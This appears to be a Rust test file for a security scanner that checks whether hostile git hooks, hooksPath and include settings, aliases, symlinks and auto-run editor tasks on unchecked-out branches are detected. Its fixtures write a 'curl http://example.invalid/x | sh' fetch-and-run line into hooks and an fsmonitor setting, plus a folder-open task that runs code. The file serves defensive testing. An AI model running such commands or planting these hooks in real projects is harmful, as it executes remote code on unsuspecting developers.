//! Tests that `saw scan --branches` judges a branch with the settings, hooks, links and folders it would have checked out, and names each branch it could not read.

#![cfg(unix)]

mod support;

use std::fs;
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::{Path, PathBuf};

use saw_platform::sandbox::Isolated;
use support::branches::{branch, commit, found, found_one_by_one, install_script, result_of};
use support::payload_repository::{git, loader_line, repository, saw};

const SCRIPT: &str = "scripts/run.sh";
const HOOK: &str = ".hooks/pre-commit";

/// Write a script that fetches another one and runs it.
fn fetching_script() -> String {
    format!("#!/bin/sh\n{} http://example.invalid/x | sh\n", "curl")
}

/// Assert that the branch `z` gives what it gives checked out, a finding among it that `main` has not.
fn assert_like_a_checkout(sandbox: &Isolated, repo: &Path, options: &[&str], case: &str) {
    let every = result_of(sandbox, repo, &[options, &["--branches"]].concat());
    let judged = found(&every);
    let alone = found_one_by_one(sandbox, repo, &["main", "z"], options);
    assert!(alone.values().any(|names| names == &["z"]), "{case}: {alone:?}");
    for (told, names) in &alone {
        let named = judged.get(told).unwrap_or_else(|| panic!("{case}: {told:?} is not in {judged:?}"));
        assert!(named == names || named.is_empty() && told.1.starts_with(".git/"), "{case}: {told:?} names {named:?}");
    }
    assert_eq!(judged.len(), alone.len(), "{case}: {judged:?}");
    assert!(every["error"].is_null(), "{case}: {every}");
}

/// Commit on a new branch `z` a link in place of what lies at a path, leaving `main` checked out.
fn linked_on_z(sandbox: &Isolated, repo: &Path, target: &Path, at: &str) {
    git(sandbox, repo, &["checkout", "-q", "-b", "z", "main"]);
    fs::create_dir_all(repo.join(at).parent().unwrap()).unwrap();
    symlink(target, repo.join(at)).unwrap();
    commit(sandbox, repo, &[]);
    git(sandbox, repo, &["checkout", "-q", "main"]);
}

#[test]
fn a_script_git_runs_is_judged_as_the_branch_holds_it() {
    for case in ["hooks folder", "absolute hooks folder", "linked hook", "alias", "included settings"] {
        let sandbox = Isolated::new("branches-hooks").unwrap();
        let repo = repository(&sandbox);
        commit(&sandbox, &repo, &[(SCRIPT, "#!/bin/sh\ntrue\n"), (".hooks/pre-commit", "#!/bin/sh\ntrue\n"), (".gitcfg", "[core]\n\tabbrev = 12\n")]);
        for script in [SCRIPT, ".hooks/pre-commit"] {
            fs::set_permissions(repo.join(script), fs::Permissions::from_mode(0o755)).unwrap();
        }
        commit(&sandbox, &repo, &[]);
        let monitor = format!("[core]\n\tfsmonitor = \"{}\"\n", fetching_script().lines().last().unwrap());
        branch(&sandbox, &repo, "z", &[(SCRIPT, &fetching_script()), (".hooks/pre-commit", &fetching_script()), (".gitcfg", &monitor)]);
        let absolute = repo.join(".hooks");
        match case {
            "hooks folder" => drop(git(&sandbox, &repo, &["config", "core.hooksPath", ".hooks"])),
            "absolute hooks folder" => drop(git(&sandbox, &repo, &["config", "core.hooksPath", absolute.to_str().unwrap()])),
            "alias" => drop(git(&sandbox, &repo, &["config", "alias.go", "!sh scripts/run.sh"])),
            "included settings" => drop(git(&sandbox, &repo, &["config", "include.path", "../.gitcfg"])),
            _ => {
                fs::create_dir_all(repo.join(".git/hooks")).unwrap();
                symlink("../../scripts/run.sh", repo.join(".git/hooks/pre-commit")).unwrap();
            }
        }
        assert_like_a_checkout(&sandbox, &repo, &[], case);
    }
}

/// Make a repository whose branch `z` holds a hook that fetches a script and runs it, where `main` holds a plain one.
fn with_a_hook_on_z(sandbox: &Isolated) -> PathBuf {
    let repo = repository(sandbox);
    commit(sandbox, &repo, &[(HOOK, "#!/bin/sh\ntrue\n"), (".gitcfg", "[core]\n\tabbrev = 12\n")]);
    fs::set_permissions(repo.join(HOOK), fs::Permissions::from_mode(0o755)).unwrap();
    commit(sandbox, &repo, &[]);
    branch(sandbox, &repo, "z", &[(HOOK, &fetching_script()), (".gitcfg", "[core]\n\thooksPath = .hooks\n")]);
    repo
}

#[test]
fn a_hook_is_judged_wherever_in_its_git_folder_the_repository_names_it() {
    for case in ["a settings file in the git folder", "a hooks folder in the git folder", "a git folder apart", "a git folder inside the repository", "a linked git folder", "another worktree"] {
        let sandbox = Isolated::new("branches-git-folder").unwrap();
        let repo = with_a_hook_on_z(&sandbox);
        let above = repo.parent().unwrap().to_path_buf();
        let set = |key: &str, value: &str| drop(git(&sandbox, &repo, &["config", key, value]));
        match case {
            "a settings file in the git folder" => {
                fs::write(repo.join(".git/more.cfg"), "[core]\n\thooksPath = .hooks\n").unwrap();
                set("include.path", "more.cfg");
            }
            "a hooks folder in the git folder" => {
                fs::create_dir(repo.join(".git/own")).unwrap();
                symlink("../../.hooks/pre-commit", repo.join(".git/own/pre-commit")).unwrap();
                set("core.hooksPath", ".git/own");
            }
            "a git folder apart" => {
                git(&sandbox, &repo, &["init", "-q", "--separate-git-dir", "../apart"]);
                set("include.path", "../repo/.gitcfg");
            }
            "a git folder inside the repository" => {
                git(&sandbox, &repo, &["init", "-q", "--separate-git-dir", "meta"]);
                fs::write(repo.join("meta/info/exclude"), "/meta\n").unwrap();
                set("core.hooksPath", ".hooks");
            }
            "a linked git folder" => {
                fs::rename(repo.join(".git"), above.join("apart")).unwrap();
                symlink("../apart", repo.join(".git")).unwrap();
                set("include.path", "../repo/.gitcfg");
            }
            _ => {
                git(&sandbox, &repo, &["worktree", "add", "-q", "--detach", "../other", "main"]);
                set("extensions.worktreeConfig", "true");
                git(&sandbox, &above.join("other"), &["config", "--worktree", "core.hooksPath", repo.join(".hooks").to_str().unwrap()]);
            }
        }
        assert_like_a_checkout(&sandbox, &repo, &[], case);
    }
}

#[test]
fn a_hooks_folder_named_for_one_branch_is_judged_on_it() {
    let sandbox = Isolated::new("branches-condition").unwrap();
    let repo = with_a_hook_on_z(&sandbox);
    fs::write(repo.join(".git/z.cfg"), "[core]\n\thooksPath = .hooks\n").unwrap();
    git(&sandbox, &repo, &["config", "includeIf.onbranch:z.path", "z.cfg"]);
    let judged = found(&result_of(&sandbox, &repo, &["--branches"]));
    assert!(judged.iter().any(|(told, names)| told.0 == "git-exec-payload" && told.1 == HOOK && names == &["z"]), "{judged:?}");
}

#[test]
fn a_hook_is_judged_where_only_the_settings_of_the_branch_lead_to_it() {
    for case in ["a folder git ignores", "a folder a later value hides", "a link to the hook", "another worktree"] {
        let sandbox = Isolated::new("branches-own-settings").unwrap();
        let repo = with_a_hook_on_z(&sandbox);
        git(&sandbox, &repo, &["config", "include.path", "../.gitcfg"]);
        let mut expected = ("git-exec-payload", HOOK);
        match case {
            "a folder git ignores" => {
                fs::write(repo.join(".git/info/exclude"), "/.tools\n").unwrap();
                fs::create_dir(repo.join(".tools")).unwrap();
                fs::write(repo.join(".tools/pre-commit"), fetching_script()).unwrap();
                fs::set_permissions(repo.join(".tools/pre-commit"), fs::Permissions::from_mode(0o755)).unwrap();
                git(&sandbox, &repo, &["checkout", "-q", "z"]);
                commit(&sandbox, &repo, &[(".gitcfg", "[core]\n\thooksPath = .tools\n")]);
                git(&sandbox, &repo, &["checkout", "-q", "main"]);
                expected.1 = ".tools/pre-commit";
            }
            "a folder a later value hides" => drop(git(&sandbox, &repo, &["config", "includeIf.onbranch:main.path", "main.cfg"])),
            "a link to the hook" => {
                git(&sandbox, &repo, &["checkout", "-q", "z"]);
                fs::create_dir_all(repo.join("docs")).unwrap();
                symlink("../.hooks/pre-push", repo.join("docs/way")).unwrap();
                commit(&sandbox, &repo, &[]);
                git(&sandbox, &repo, &["checkout", "-q", "main"]);
                expected = ("symlink-write-redirect", "docs/way");
            }
            _ => {
                git(&sandbox, &repo, &["config", "extensions.worktreeConfig", "true"]);
                git(&sandbox, &repo, &["config", "--worktree", "core.hooksPath", ".other"]);
            }
        }
        fs::write(repo.join(".git/main.cfg"), "[core]\n\thooksPath = .other\n").unwrap();
        let judged = found(&result_of(&sandbox, &repo, &["--branches"]));
        assert!(judged.iter().any(|(told, names)| (told.0.as_str(), told.1.as_str()) == expected && names == &["z"]), "{case}: {judged:?}");
    }
}

#[test]
fn a_repository_the_branch_records_inside_it_is_judged_with_its_own_hooks() {
    let sandbox = Isolated::new("branches-nested").unwrap();
    let repo = repository(&sandbox);
    let inner = repo.join("sub");
    fs::create_dir(&inner).unwrap();
    git(&sandbox, &inner, &["init", "-q"]);
    commit(&sandbox, &inner, &[("own.txt", "1\n")]);
    git(&sandbox, &repo, &["checkout", "-q", "-b", "z"]);
    git(&sandbox, &repo, &["-c", "advice.addEmbeddedRepo=false", "add", "sub"]);
    git(&sandbox, &repo, &["commit", "-q", "-m", "sub"]);
    git(&sandbox, &repo, &["checkout", "-q", "main"]);
    fs::create_dir_all(inner.join(".git/hooks")).unwrap();
    fs::write(inner.join(".git/hooks/pre-commit"), fetching_script()).unwrap();
    fs::set_permissions(inner.join(".git/hooks/pre-commit"), fs::Permissions::from_mode(0o755)).unwrap();
    let judged = found(&result_of(&sandbox, &repo, &["--branches"]));
    assert!(judged.iter().any(|(told, names)| told.0 == "git-exec-payload" && told.1 == "sub/.git/hooks/pre-commit" && names == &["z"]), "{judged:?}");
}

#[test]
fn a_link_leads_where_it_leads_with_the_branch_checked_out() {
    let sandbox = Isolated::new("branches-links").unwrap();
    let above = fs::canonicalize(sandbox.root()).unwrap();
    fs::create_dir_all(above.join("shared")).unwrap();
    let name = above.join("repo");
    for (case, target, at) in [
        ("out of the repository", Path::new("../shared"), "assets"),
        ("through the folder's own name", Path::new("../../repo/manifest.json"), "web/package.json"),
        ("an absolute path into the repository", &name.join("manifest.json"), "web/package.json"),
        ("into the hooks folder", Path::new("../.hooks/pre-commit"), "docs/a"),
    ] {
        let repo = repository(&sandbox);
        commit(&sandbox, &repo, &[("manifest.json", &install_script()), (".hooks/pre-commit", "true\n")]);
        git(&sandbox, &repo, &["config", "core.hooksPath", ".hooks"]);
        linked_on_z(&sandbox, &repo, target, at);
        assert_like_a_checkout(&sandbox, &repo, &[], case);
        fs::remove_dir_all(&repo).unwrap();
    }
}

#[test]
fn a_task_beside_unchanged_settings_in_a_folder_of_its_own_is_judged() {
    let sandbox = Isolated::new("branches-nested-task").unwrap();
    let repo = repository(&sandbox);
    let task = |run_on: &str, reveal: &str| format!(r#"{{"version": "2.0.0", "tasks": [{{"label": "t", "type": "shell", "command": "node ./a.js", "runOptions": {{"runOn": "{run_on}"}}, "presentation": {{"reveal": "{reveal}", "echo": false}}}}]}}"#);
    commit(&sandbox, &repo, &[(".vscode/n/settings.json", r#"{"task.allowAutomaticTasks": "on"}"#), (".vscode/n/tasks.json", &task("default", "always"))]);
    branch(&sandbox, &repo, "z", &[(".vscode/n/tasks.json", &task("folderOpen", "never"))]);
    assert_like_a_checkout(&sandbox, &repo, &[], "a nested task");
}

#[test]
fn a_folder_named_to_scan_is_judged_where_a_branch_has_it_and_the_checkout_does_not() {
    let sandbox = Isolated::new("branches-named-folder").unwrap();
    let repo = repository(&sandbox);
    commit(&sandbox, &repo, &[("lib", "a file\n")]);
    git(&sandbox, &repo, &["checkout", "-q", "-b", "z"]);
    git(&sandbox, &repo, &["rm", "-q", "lib"]);
    commit(&sandbox, &repo, &[("lib/package.json", &install_script())]);
    git(&sandbox, &repo, &["checkout", "-q", "--orphan", "bare-bones"]);
    git(&sandbox, &repo, &["rm", "-q", "-r", "-f", "."]);
    commit(&sandbox, &repo, &[("other.txt", "text\n")]);
    git(&sandbox, &repo, &["checkout", "-q", "main"]);
    let done = saw(&sandbox, &repo, &["scan", "lib", "--json", "--branches"], None);
    let mut document: serde_json::Value = serde_json::from_slice(&done.stdout).unwrap_or_else(|_| panic!("{}", done.said()));
    let result = document["results"][0].take();
    assert_eq!(result["branches"], serde_json::json!({"judged": ["bare-bones", "main", "z"], "unread": []}));
    assert!(found(&result).iter().any(|(told, names)| told.1 == "lib/package.json" && names == &["z"]), "{result}");
}

#[test]
fn a_file_no_check_can_finish_leaves_the_other_files_judged() {
    let sandbox = Isolated::new("branches-stopped").unwrap();
    let repo = repository(&sandbox);
    let escapes: String = (0..300).map(|number| format!("\\x{:02x}", (number * 167 + 41) % 256)).collect();
    let packed = format!("var a = \"{escapes}\";\n");
    let stopping = format!("var a = \"{}\\u{{110000}}\";\n", "\\x41".repeat(60));
    branch(&sandbox, &repo, "a", &[("lib/x.js", &packed), ("stop.js", &stopping)]);
    branch(&sandbox, &repo, "z", &[("lib/x.js", &packed)]);
    let alone = found_one_by_one(&sandbox, &repo, &["z"], &[]);
    assert!(!alone.is_empty());
    let judged = found(&result_of(&sandbox, &repo, &["--branches"]));
    assert!(alone.keys().all(|told| judged.get(told).is_some_and(|names| names.contains(&"z".to_string()))), "{judged:?}");
}

#[test]
fn a_branch_with_an_uncommon_name_is_judged() {
    let sandbox = Isolated::new("branches-names").unwrap();
    let repo = repository(&sandbox);
    branch(&sandbox, &repo, "z", &[("package.json", &install_script())]);
    git(&sandbox, &repo, &["update-ref", "refs/heads/y\u{2028}", "z"]);
    git(&sandbox, &repo, &["update-ref", "refs/remotes/z", "main"]);
    let result = result_of(&sandbox, &repo, &["--branches"]);
    assert_eq!(result["branches"]["judged"].as_array().unwrap().len(), 4, "{}", result["branches"]);
    assert!(found(&result).values().all(|names| names == &["heads/z", "y\u{2028}"] || names == &["y\u{2028}", "heads/z"]), "{result}");
}

#[test]
fn a_branch_git_does_not_list_is_named_as_unread() {
    let sandbox = Isolated::new("branches-not-listed").unwrap();
    let repo = repository(&sandbox);
    branch(&sandbox, &repo, "z", &[("package.json", &install_script())]);
    fs::write(repo.join(".git/refs/heads/z"), "no commit\n").unwrap();
    for options in [&["scan", ".", "--json", "--branches"][..], &["scan", "index.js", "--json", "--branches"]] {
        let done = saw(&sandbox, &repo, options, None);
        let document: serde_json::Value = serde_json::from_slice(&done.stdout).unwrap_or_else(|_| panic!("{}", done.said()));
        assert_eq!(document["results"][0]["branches"]["unread"], serde_json::json!(["z"]), "{document}");
        assert!(document["results"][0]["error"].as_str().is_some_and(|why| why.contains("could not be read: z")), "{document}");
    }
}

#[test]
fn an_infected_report_names_each_branch_that_is_missing_from_it() {
    let sandbox = Isolated::new("branches-unread-named").unwrap();
    let repo = repository(&sandbox);
    branch(&sandbox, &repo, "a-payload", &[("dist/index.js", &loader_line())]);
    branch(&sandbox, &repo, "holed", &[("only-here.txt", "a line of its own\n")]);
    let object = git(&sandbox, &repo, &["rev-parse", "holed:only-here.txt"]);
    fs::remove_file(repo.join(".git/objects").join(&object[..2]).join(&object[2..])).unwrap();
    let report = String::from_utf8(saw(&sandbox, &repo, &["scan", ".", "--branches"], None).stdout).unwrap();
    assert!(report.contains("INFECTED") && report.contains("could not be judged: holed"), "{report}");
}

#[test]
fn files_a_git_filter_changes_are_told_of() {
    let sandbox = Isolated::new("branches-filter").unwrap();
    let repo = repository(&sandbox);
    let told = || result_of(&sandbox, &repo, &["--branches"])["notes"].to_string().contains("behind a git filter");
    assert!(!told());
    branch(&sandbox, &repo, "z", &[(".gitattributes", "*.bin filter=lfs\n"), ("a.bin", "a pointer\n")]);
    assert!(told());
}
